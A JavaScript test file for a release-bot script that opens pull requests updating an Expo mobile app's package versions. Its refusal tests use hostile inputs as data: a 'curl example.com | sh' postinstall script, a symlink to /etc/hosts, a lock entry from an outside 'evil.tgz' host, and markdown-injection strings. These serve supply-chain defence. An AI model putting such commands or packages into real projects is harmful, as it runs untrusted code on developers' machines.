import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { CLOSE_COMMENT, Refused, TITLE, blobId, run } from "./expo-versions-pr.mjs";

const REPO = "cwaits6/two42";
const BOT = "cwaits6-release-bot[bot]";
const BRANCH = "chore/expo-supported-versions";
const BASE_SHA = "a".repeat(40);
const OLD_HEAD = "b".repeat(40);
const PATCH = Buffer.from("diff --git a/node_modules/expo-contacts/x b/node_modules/expo-contacts/x\n");
const OLD_PATCH = "expo-contacts+58.0.12.patch";
const NEW_PATCH = "expo-contacts+58.0.14.patch";

const json = (value) => `${JSON.stringify(value, null, 2)}\n`;
const basePkg = () => ({
  name: "two42-mobile",
  dependencies: { expo: "~58.1.0", "expo-contacts": "~58.0.12", "expo-font": "~58.0.12", react: "19.3.1", "react-native": "0.88.2" },
  devDependencies: { "jest-expo": "^58.0.16" },
  scripts: { postinstall: "patch-package" },
});
const lockFor = (pkg, more = {}) => {
  const packages = { "": { name: pkg.name } };
  for (const [name, specifier] of Object.entries({ ...pkg.dependencies, ...pkg.devDependencies })) {
    const version = specifier.replace(/^[~^]/, "");
    packages[`node_modules/${name}`] = {
      version,
      resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`,
      integrity: "sha512-x",
    };
  }
  return { lockfileVersion: 3, packages: { ...packages, ...more } };
};

const dirs = [];
afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
});

/**
 * FILES_DIR as the first job hands it over. `edit(pkg)` moves versions;
 * the lock file follows the package list unless `lock` is given.
 */
function files({ edit, lock, patches = { [OLD_PATCH]: PATCH }, report = {}, extra } = {}) {
  const dir = mkdtempSync(join(tmpdir(), "expo-versions-pr-"));
  dirs.push(dir);
  const pkg = basePkg();
  edit?.(pkg);
  mkdirSync(join(dir, "mobile", "patches"), { recursive: true });
  writeFileSync(join(dir, "mobile", "package.json"), json(pkg));
  writeFileSync(join(dir, "mobile", "package-lock.json"), json(lock ?? lockFor(pkg)));
  for (const [name, bytes] of Object.entries(patches)) writeFileSync(join(dir, "mobile", "patches", name), bytes);
  writeFileSync(
    join(dir, "report.json"),
    json({ baseSha: BASE_SHA, sdk: 58, held: [], carried: [], listProblems: [], plugins: [], ...report }),
  );
  extra?.(dir);
  return dir;
}

/**
 * GitHub, as far as the script uses it. `pull` is the open pull request,
 * `head` the branch's commit, `ahead` its commits that main does not have,
 * `mainInstalls` versions in main's lock file that differ from its package list,
 * `main` the commit main is at when the script asks.
 */
function github({ pull = null, head = null, ahead = [], behaviors = { "expo-contacts": "saving a contact with a birthday" }, headCommit, headMoves = false, pushedAtWrite = false, mainInstalls = {}, aheadBy, main = BASE_SHA } = {}) {
  const requests = [];
  const basePkgText = json(basePkg());
  const baseLock = lockFor(basePkg());
  for (const [name, version] of Object.entries(mainInstalls)) baseLock.packages[`node_modules/${name}`].version = version;
  const baseLockText = json(baseLock);
  let refReads = 0;
  let pushed = false;
  const reply = (status, body) => ({
    ok: status < 400,
    status,
    json: async () => body,
    text: async () => body,
  });
  const fetchImpl = async (url, { method, body }) => {
    const path = url.replace("https://api.github.com", "").replace(`/repos/${REPO}`, "");
    const sent = body ? JSON.parse(body) : undefined;
    requests.push({ method, path, body: sent });
    if (method === "GET") {
      if (path === "") return reply(200, { node_id: "repo-id" });
      if (path === `/contents/mobile?ref=${BASE_SHA}`) {
        return reply(200, [
          { name: "package.json", type: "file", sha: blobId(Buffer.from(basePkgText)) },
          { name: "package-lock.json", type: "file", sha: blobId(Buffer.from(baseLockText)) },
          { name: "patches", type: "dir", sha: "d".repeat(40) },
        ]);
      }
      if (path === `/contents/mobile/patches?ref=${BASE_SHA}`) {
        return reply(200, [
          { name: "behaviors.json", type: "file", sha: "e".repeat(40) },
          { name: OLD_PATCH, type: "file", sha: blobId(PATCH) },
        ]);
      }
      if (path === `/contents/mobile/package.json?ref=${BASE_SHA}`) return reply(200, basePkgText);
      if (path === `/contents/mobile/package-lock.json?ref=${BASE_SHA}`) return reply(200, baseLockText);
      if (path === `/contents/mobile/patches/behaviors.json?ref=${BASE_SHA}`) return reply(200, json(behaviors));
      if (path === "/git/ref/heads/main") return reply(200, { object: { sha: main } });
      if (path.startsWith("/pulls?")) return reply(200, [pull].flat().filter(Boolean));
      if (path === `/git/ref/heads/${BRANCH}`) {
        refReads += 1;
        if (!head) return reply(404, {});
        return reply(200, { object: { sha: pushed || (headMoves && refReads > 1) ? "f".repeat(40) : head } });
      }
      if (path.startsWith(`/compare/${BASE_SHA}...`)) return reply(200, { ahead_by: aheadBy ?? ahead.length, commits: ahead });
      if (path === `/git/commits/${BASE_SHA}`) return reply(200, { tree: { sha: "base-tree" } });
      if (path === `/git/commits/${head}`) return reply(200, headCommit ?? { tree: { sha: "old-tree" }, parents: [{ sha: "c".repeat(40) }] });
      if (path === `/users/${encodeURIComponent(BOT)}`) return reply(200, { id: 269082166 });
    }
    if (method === "POST" && path === "/git/blobs") return reply(201, { sha: blobId(Buffer.from(sent.content, "base64")) });
    if (method === "POST" && path === "/git/trees") return reply(201, { sha: "new-tree" });
    if (method === "POST" && path === "/git/commits") return reply(201, { sha: "9".repeat(40) });
    if (method === "POST" && path === "/git/refs") return reply(201, {});
    if (method === "POST" && path === "/graphql") {
      // A person pushes between the last read and the write.
      pushed = headMoves || pushedAtWrite;
      return reply(200, pushed ? { errors: [{ message: "stale" }] } : { data: {} });
    }
    if (method === "POST" && path === "/pulls") return reply(201, { number: 77 });
    if (method === "PATCH" && path.startsWith("/pulls/")) return reply(200, {});
    if (method === "POST" && /^\/issues\/\d+\/comments$/.test(path)) return reply(201, {});
    throw new Error(`unexpected request: ${method} ${path}`);
  };
  const writes = () => requests.filter((r) => r.method !== "GET");
  const sent = (method, path) => requests.find((r) => r.method === method && r.path === path);
  const refWrite = () => sent("POST", "/graphql")?.body.variables.input.refUpdates[0];
  return { fetchImpl, requests, writes, sent, refWrite };
}

const botPull = { number: 41, user: { login: BOT }, head: { repo: { full_name: REPO } } };
const signed = { verification: { verified: true } };
const botCommit = { author: { login: BOT }, committer: { login: BOT }, commit: signed };
const personCommit = { author: { login: "someone" }, committer: { login: "someone" }, commit: signed };
const personPull = { number: 52, user: { login: "someone" }, head: { repo: { full_name: REPO } } };
// An edit on GitHub's website: GitHub commits and signs it for the person.
const webEdit = { author: { login: "someone" }, committer: { login: "web-flow" }, commit: signed };
const start = (dir, gh, more = {}) =>
  run({ GH_TOKEN: "t", GITHUB_REPOSITORY: REPO, BASE_SHA, FILES_DIR: dir, BOT_LOGIN: BOT, BRANCH, ...more }, gh.fetchImpl);
const moveTwo = (pkg) => {
  pkg.dependencies.react = "19.3.0";
  pkg.devDependencies["jest-expo"] = "~58.0.18";
};
const carry = (pkg) => {
  pkg.dependencies["expo-contacts"] = "~58.0.14";
};

describe("no change", () => {
  it("opens no pull request and makes no commit", async () => {
    const gh = github();
    const { status, summary } = await start(files(), gh);
    expect(status).toBe(0);
    expect(gh.writes()).toEqual([]);
    expect(summary.join("\n")).toContain("already has the versions Expo supports");
  });

  it("opens no pull request when a held-back package is the only change, and says why", async () => {
    const gh = github();
    const dir = files({
      report: { held: [{ name: "expo-contacts", from: "58.0.12", to: "58.0.14", reason: "patch-does-not-apply" }] },
    });
    const { status, summary } = await start(dir, gh);
    expect(status).toBe(0);
    expect(gh.writes()).toEqual([]);
    expect(summary.join("\n")).toContain("`expo-contacts` is held back at 58.0.12: its patch does not apply to 58.0.14.");
  });

  it("closes its open pull request with the comment and deletes the branch", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit] });
    const { status } = await start(files(), gh);
    expect(status).toBe(0);
    expect(gh.sent("POST", "/issues/41/comments").body).toEqual({ body: "main already has these versions." });
    expect(CLOSE_COMMENT).toBe("main already has these versions.");
    expect(gh.sent("PATCH", "/pulls/41").body).toEqual({ state: "closed" });
    expect(gh.refWrite()).toEqual({ name: `refs/heads/${BRANCH}`, beforeOid: OLD_HEAD, afterOid: "0".repeat(40), force: true });
  });

  it("leaves the pull request and its branch when the branch changed during the run", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit], headMoves: true });
    const { status, summary } = await start(files(), gh);
    expect(status).toBe(1);
    expect(gh.writes()).toEqual([]);
    expect(summary.join("\n")).toContain("changed during the run");
  });

  it("says the branch was not deleted when a push lands after the last read", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit], pushedAtWrite: true });
    const { summary } = await start(files(), gh);
    expect(summary.join("\n")).toContain("so it was not deleted");
  });

  it("leaves the pull request open when a person pushed to the branch", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit, personCommit] });
    const { status, summary } = await start(files(), gh);
    expect(status).toBe(0);
    expect(gh.writes()).toEqual([]);
    expect(summary.join("\n")).toContain("stays open, because a person pushed a commit");
  });
});

describe("a change", () => {
  it("opens one pull request against main with the title, from one signed-off commit on main", async () => {
    const gh = github();
    const { status } = await start(files({ edit: moveTwo }), gh);
    expect(status).toBe(0);
    const commits = gh.requests.filter((r) => r.method === "POST" && r.path === "/git/commits");
    expect(commits).toHaveLength(1);
    expect(commits[0].body.parents).toEqual([BASE_SHA]);
    expect(commits[0].body.author).toBeUndefined();
    expect(commits[0].body.message.split("\n")).toEqual([
      "chore(mobile): update the phone app to the versions Expo supports",
      "",
      "Signed-off-by: cwaits6-release-bot[bot] <269082166+cwaits6-release-bot[bot]@users.noreply.github.com>",
    ]);
    expect(gh.sent("POST", "/git/refs").body).toEqual({ ref: `refs/heads/${BRANCH}`, sha: "9".repeat(40) });
    const pulls = gh.requests.filter((r) => r.method === "POST" && r.path === "/pulls");
    expect(pulls).toHaveLength(1);
    expect(pulls[0].body).toMatchObject({ base: "main", head: BRANCH, title: TITLE });
    expect(TITLE).toBe("chore(mobile): update the phone app to the versions Expo supports");
  });

  it("writes a body that starts with No ticket, lists each move, names the SDK and asks for the iPhone check", async () => {
    const gh = github();
    await start(files({ edit: moveTwo }), gh);
    const { body } = gh.sent("POST", "/pulls").body;
    expect(body.split("\n")[0]).toBe("No ticket");
    expect(body).toContain("| `jest-expo` | `^58.0.16` | `~58.0.18` |");
    expect(body).toContain("| `react` | `19.3.1` | `19.3.0` |");
    expect(body).toContain(`on \`main\` at \`${BASE_SHA}\`, Expo SDK 58.`);
    expect(body).toContain("Run the local iPhone check and merge only when it passes: in `mobile/`, `npm run ios:check -- all`.");
    expect(body).not.toContain("## Patched packages");
    expect(body).not.toContain("## Renovate's list");
  });

  it("never asks GitHub to merge or to turn on automatic merge", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit] });
    await start(files({ edit: moveTwo }), gh);
    expect(gh.requests.filter((r) => /merge/i.test(`${r.path} ${r.body?.query ?? ""}`))).toEqual([]);
  });

  it("updates the open pull request and remakes its branch from main", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit] });
    const { status } = await start(files({ edit: moveTwo }), gh);
    expect(status).toBe(0);
    expect(gh.sent("POST", "/pulls")).toBeUndefined();
    expect(gh.sent("POST", "/git/commits").body.parents).toEqual([BASE_SHA]);
    expect(gh.refWrite()).toEqual({ name: `refs/heads/${BRANCH}`, beforeOid: OLD_HEAD, afterOid: "9".repeat(40), force: true });
    const update = gh.sent("PATCH", "/pulls/41").body;
    expect(update.title).toBe(TITLE);
    expect(update.body).toContain("| `react` | `19.3.1` | `19.3.0` |");
  });

  it("makes no second commit when the branch already has this change on this main", async () => {
    const gh = github({
      pull: botPull,
      head: OLD_HEAD,
      ahead: [botCommit],
      headCommit: { tree: { sha: "new-tree" }, parents: [{ sha: BASE_SHA }] },
    });
    await start(files({ edit: moveTwo }), gh);
    expect(gh.sent("POST", "/git/commits")).toBeUndefined();
    expect(gh.refWrite()).toBeUndefined();
    expect(gh.sent("PATCH", "/pulls/41")).toBeTruthy();
  });

  it("leaves the branch alone when a person pushed a commit to it, and says why", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit, personCommit] });
    const { status, summary } = await start(files({ edit: moveTwo }), gh);
    expect(status).toBe(0);
    expect(gh.writes()).toEqual([]);
    expect(summary.join("\n")).toContain("a person pushed a commit to `chore/expo-supported-versions`");
  });

  for (const [what, commit] of [
    ["amended the bot's commit", { ...botCommit, committer: { login: "someone" } }],
    ["left a commit GitHub did not sign", { ...botCommit, commit: { verification: { verified: false } } }],
  ]) {
    it(`leaves the branch alone when a person ${what}`, async () => {
      const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [commit] });
      const { summary } = await start(files({ edit: moveTwo }), gh);
      expect(gh.writes()).toEqual([]);
      expect(summary.join("\n")).toContain("a person pushed a commit");
    });
  }

  for (const [what, ahead] of [
    ["edited a file on GitHub's website after the bot's commit", [botCommit, webEdit]],
    ["replaced the bot's commit with an edit on GitHub's website", [webEdit]],
    ["left two commits that both look like the bot's", [botCommit, botCommit]],
  ]) {
    it(`leaves the branch alone when a person ${what}`, async () => {
      const gh = github({ pull: botPull, head: OLD_HEAD, ahead });
      const { summary } = await start(files({ edit: moveTwo }), gh);
      expect(gh.writes()).toEqual([]);
      expect(summary.join("\n")).toContain("a person pushed a commit");
    });
  }

  it("leaves the branch alone when GitHub does not list every commit on it", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit], aheadBy: 300 });
    await start(files({ edit: moveTwo }), gh);
    expect(gh.writes()).toEqual([]);
  });

  it("opens no second pull request when a person opened one from the branch", async () => {
    const gh = github({ pull: personPull, head: OLD_HEAD, ahead: [botCommit] });
    const { status, summary } = await start(files({ edit: moveTwo }), gh);
    expect(status).toBe(0);
    expect(gh.writes()).toEqual([]);
    expect(summary.join("\n")).toContain("a person pushed a commit");
  });

  it("fails the run when a person's commit is on the branch and no pull request is open", async () => {
    const gh = github({ head: OLD_HEAD, ahead: [botCommit, personCommit] });
    const { status, summary } = await start(files({ edit: moveTwo }), gh);
    expect(status).toBe(1);
    expect(gh.writes()).toEqual([]);
    expect(summary.join("\n")).toContain("has a person's commit and no open pull request, so no pull request can open. Delete the branch");
  });

  it("remakes a branch that has this change on an older main", async () => {
    const gh = github({
      pull: botPull,
      head: OLD_HEAD,
      ahead: [botCommit],
      headCommit: { tree: { sha: "new-tree" }, parents: [{ sha: "c".repeat(40) }] },
    });
    await start(files({ edit: moveTwo }), gh);
    expect(gh.sent("POST", "/git/commits").body.parents).toEqual([BASE_SHA]);
    expect(gh.refWrite()).toMatchObject({ beforeOid: OLD_HEAD, force: true });
  });

  it("names each config plugin Expo's tool offered", async () => {
    const gh = github();
    await start(files({ edit: moveTwo, report: { plugins: ["expo-status-bar", "@expo/ui"] } }), gh);
    expect(gh.sent("POST", "/pulls").body.body).toContain(
      "Expo's update tool offered to add these config plugins to `mobile/app.config.ts`: `@expo/ui`, `expo-status-bar`. This pull request does not change that file.",
    );
  });

  it("says nothing about config plugins when the tool offered none", async () => {
    const gh = github();
    await start(files({ edit: moveTwo }), gh);
    expect(gh.sent("POST", "/pulls").body.body).not.toContain("config plugin");
  });

  it("opens a new pull request on a branch left by one the maintainer closed", async () => {
    const gh = github({ head: OLD_HEAD, ahead: [botCommit] });
    await start(files({ edit: moveTwo }), gh);
    expect(gh.refWrite()).toMatchObject({ beforeOid: OLD_HEAD, force: true });
    expect(gh.sent("POST", "/pulls")).toBeTruthy();
  });

  it("does not overwrite a branch that changed during the run", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit], pushedAtWrite: true });
    const { status, summary } = await start(files({ edit: moveTwo }), gh);
    expect(status).toBe(1);
    expect(summary.join("\n")).toContain("changed during the run");
    expect(gh.sent("PATCH", "/pulls/41")).toBeUndefined();
  });
});

describe("a re-run", () => {
  const moved = "c".repeat(40);

  it("stops with nothing committed when main has moved, and says to start a new run", async () => {
    const gh = github({ main: moved });
    const { status, summary } = await start(files({ edit: moveTwo }), gh, { RUN_ATTEMPT: "2" });
    expect(status).toBe(1);
    expect(gh.writes()).toEqual([]);
    expect(summary.join("\n")).toContain("Start a new run instead");
  });

  it("does not close the open pull request when main has moved", async () => {
    const gh = github({ pull: botPull, head: OLD_HEAD, ahead: [botCommit], main: moved });
    const { status } = await start(files(), gh, { RUN_ATTEMPT: "3" });
    expect(status).toBe(1);
    expect(gh.writes()).toEqual([]);
  });

  it("goes on when main is still at the run's commit", async () => {
    const gh = github();
    const { status } = await start(files({ edit: moveTwo }), gh, { RUN_ATTEMPT: "2" });
    expect(status).toBe(0);
    expect(gh.sent("POST", "/pulls")).toBeTruthy();
  });

  it("does not ask where main is on a first attempt", async () => {
    const gh = github({ main: moved });
    const { status } = await start(files({ edit: moveTwo }), gh, { RUN_ATTEMPT: "1" });
    expect(status).toBe(0);
    expect(gh.sent("GET", "/git/ref/heads/main")).toBeUndefined();
    expect(gh.sent("POST", "/pulls")).toBeTruthy();
  });
});

describe("a patched package", () => {
  it("commits a carried patch under the new name, without the old one, in the same commit", async () => {
    const gh = github();
    const { status } = await start(files({ edit: carry, patches: { [NEW_PATCH]: PATCH } }), gh);
    expect(status).toBe(0);
    const { tree } = gh.sent("POST", "/git/trees").body;
    expect(tree).toContainEqual({ path: `mobile/patches/${NEW_PATCH}`, mode: "100644", type: "blob", sha: blobId(PATCH) });
    expect(tree).toContainEqual({ path: `mobile/patches/${OLD_PATCH}`, mode: "100644", type: "blob", sha: null });
    expect(gh.requests.filter((r) => r.path === "/git/commits" && r.method === "POST")).toHaveLength(1);
    const { body } = gh.sent("POST", "/pulls").body;
    expect(body).toContain(
      "- `expo-contacts` moved from 58.0.12 to 58.0.14. Its patch applies to the new version without change and is now `mobile/patches/expo-contacts+58.0.14.patch`. Check on the iPhone: saving a contact with a birthday.",
    );
  });

  it("gives the version main installs as the old one when the patch file is named for an older version", async () => {
    const gh = github({ mainInstalls: { "expo-contacts": "58.0.13" } });
    await start(files({ edit: carry, patches: { [NEW_PATCH]: PATCH } }), gh);
    expect(gh.sent("POST", "/pulls").body.body).toContain("- `expo-contacts` moved from 58.0.13 to 58.0.14.");
  });

  it("says a package is held back, why, and what to check", async () => {
    const gh = github();
    const dir = files({
      edit: moveTwo,
      report: { held: [{ name: "expo-contacts", from: "58.0.12", to: "58.0.14", reason: "patch-does-not-apply" }] },
    });
    await start(dir, gh);
    expect(gh.sent("POST", "/pulls").body.body).toContain(
      "- `expo-contacts` is held back at 58.0.12: its patch does not apply to 58.0.14. Check on the iPhone: saving a contact with a birthday.",
    );
  });

  it("opens the pull request and fails the run when no patched behavior is written down", async () => {
    const gh = github({ behaviors: {} });
    const { status, summary } = await start(files({ edit: carry, patches: { [NEW_PATCH]: PATCH } }), gh);
    expect(gh.sent("POST", "/pulls").body.body).toContain(
      "`expo-contacts` moved from 58.0.12 to 58.0.14 and has a patch, now `mobile/patches/expo-contacts+58.0.14.patch`, but no patched behavior is written down for it in `mobile/patches/behaviors.json`.",
    );
    expect(status).toBe(1);
    expect(summary.join("\n")).toContain("`expo-contacts` moved and has a patch, but no patched behavior is written down");
  });
});

describe("Renovate's list", () => {
  for (const [kind, text] of [
    ["not-on-renovate-list", "`typescript`: Expo pins it, and Renovate can still move it by a major or minor version."],
    ["not-pinned-by-expo", "`typescript`: it is on Renovate's list, and Expo does not pin it."],
  ]) {
    it(`opens the pull request, then fails the run and names the package (${kind})`, async () => {
      const gh = github();
      const dir = files({ edit: moveTwo, report: { listProblems: [{ kind, name: "typescript" }] } });
      const { status, summary } = await start(dir, gh);
      expect(gh.sent("POST", "/pulls").body.body).toContain(`- ${text}`);
      expect(status).toBe(1);
      expect(summary.join("\n")).toContain(text);
    });
  }

  it("fails the run for a difference when the tool changed nothing", async () => {
    const gh = github();
    const dir = files({ report: { listProblems: [{ kind: "not-pinned-by-expo", name: "react-native-web" }] } });
    const { status } = await start(dir, gh);
    expect(status).toBe(1);
    expect(gh.writes()).toEqual([]);
  });
});

describe("files this job refuses", () => {
  const refused = async (dir) => {
    const gh = github();
    await expect(start(dir, gh)).rejects.toThrow(Refused);
    expect(gh.writes()).toEqual([]);
  };

  it("refuses a file other than the package list, the lock file and a patch", async () => {
    await refused(files({ edit: moveTwo, extra: (dir) => writeFileSync(join(dir, "mobile", "app.config.ts"), "") }));
    await refused(files({ edit: moveTwo, extra: (dir) => writeFileSync(join(dir, "mobile", "patches", "behaviors.json"), "{}") }));
  });

  it("refuses a link", async () => {
    await refused(files({ edit: moveTwo, extra: (dir) => symlinkSync("/etc/hosts", join(dir, "mobile", "patches", "a+1.0.0.patch")) }));
  });

  it("refuses a package list that keeps Expo's exclude switch, so a hold-back leaves nothing on main", async () => {
    await refused(files({ edit: (pkg) => { pkg.expo = { install: { exclude: ["expo-contacts"] } }; } }));
  });

  it("refuses a package added, a script changed, and a version that is not a plain version", async () => {
    await refused(files({ edit: (pkg) => { pkg.dependencies.extra = "1.0.0"; } }));
    await refused(files({ edit: (pkg) => { pkg.scripts.postinstall = "curl example.com | sh"; } }));
    await refused(files({ edit: (pkg) => { pkg.dependencies.react = "github:someone/react"; } }));
  });

  it("refuses another Expo SDK", async () => {
    await refused(files({ edit: (pkg) => { pkg.dependencies.expo = "~59.0.0"; } }));
  });

  it("refuses a lock file that installs another Expo SDK than the package list", async () => {
    const lock = lockFor(basePkg());
    lock.packages["node_modules/expo"].version = "59.0.0";
    await refused(files({ lock }));
  });

  it("refuses a lock file entry from outside the npm registry", async () => {
    const pkg = basePkg();
    moveTwo(pkg);
    const lock = lockFor(pkg, { "node_modules/evil": { version: "1.0.0", resolved: "https://example.com/evil.tgz", integrity: "sha512-x" } });
    await refused(files({ edit: moveTwo, lock }));
  });

  it("refuses a lock file entry with no integrity", async () => {
    const lock = lockFor(basePkg(), {
      "node_modules/plain": { version: "1.0.0", resolved: "https://registry.npmjs.org/plain/-/plain-1.0.0.tgz" },
    });
    await refused(files({ lock }));
  });

  it("refuses a patch renamed for another package", async () => {
    await refused(files({ patches: { "expo-font+58.0.12.patch": PATCH } }));
  });

  it("refuses a report that calls a package held back when its version moved", async () => {
    await refused(
      files({
        edit: carry,
        report: { held: [{ name: "expo-contacts", from: "58.0.12", to: "58.0.14", reason: "patch-does-not-apply" }] },
      }),
    );
  });

  it("refuses a report with a config plugin that is not a package name, or with no plugin list", async () => {
    await refused(files({ edit: moveTwo, report: { plugins: ["x`\n## Injected"] } }));
    await refused(files({ edit: moveTwo, report: { plugins: [{ name: "expo-status-bar" }] } }));
    await refused(files({ edit: moveTwo, report: { plugins: undefined } }));
  });

  it("refuses a patch whose content changed, under the old name or a new one", async () => {
    await refused(files({ edit: moveTwo, patches: { [OLD_PATCH]: Buffer.from("other\n") } }));
    await refused(files({ edit: carry, patches: { [NEW_PATCH]: Buffer.from("other\n") } }));
  });

  it("refuses a patch added, and a new name that is not the version the lock file installs", async () => {
    await refused(files({ edit: carry, patches: { [OLD_PATCH]: PATCH, [NEW_PATCH]: PATCH } }));
    await refused(files({ edit: carry, patches: { "expo-contacts+58.0.99.patch": PATCH } }));
  });

  it("refuses a report with a name or a reason it does not know", async () => {
    await refused(files({ report: { held: [{ name: "left-pad", from: "1.0.0", to: "1.0.1", reason: "patch-does-not-apply" }] } }));
    await refused(files({ report: { listProblems: [{ kind: "not-pinned-by-expo", name: "x`\n## Injected" }] } }));
    await refused(files({ report: { baseSha: "c".repeat(40) } }));
  });
});
